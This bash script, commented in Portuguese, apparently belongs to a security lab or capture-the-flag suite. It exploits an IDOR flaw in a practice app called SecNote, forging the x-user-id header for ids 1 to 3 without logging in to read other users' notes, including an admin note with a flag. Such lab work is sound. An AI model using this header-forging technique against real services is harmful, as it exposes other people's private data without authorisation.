#!/usr/bin/env bash
# SEC-02: broken access control (IDOR) no GET /api/notes do SecNote.
# O endpoint confia no header x-user-id e NAO autentica. Qualquer um troca
# o id e le a nota de outro dono. A nota do usuario 3 (admin) tem a FLAG.
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
exige_alvo "$SECNOTE/" "SecNote"
inicia_evidencia "secnote_02_idor_notes.txt"

log "# sem login nenhum, so trocando o x-user-id de 1 a 3"
for uid in 1 2 3; do
    log ""
    log "## x-user-id: $uid"
    req "le notas do dono $uid" \
        -X GET "$SECNOTE/api/notes" \
        -H "x-user-id: $uid"
done

echo
echo ">>> Esperado: uid=3 devolve a nota do admin com FLAG{secnote_admin_sqli_ok_gID}. Evidencia em $ARQ_EVID"
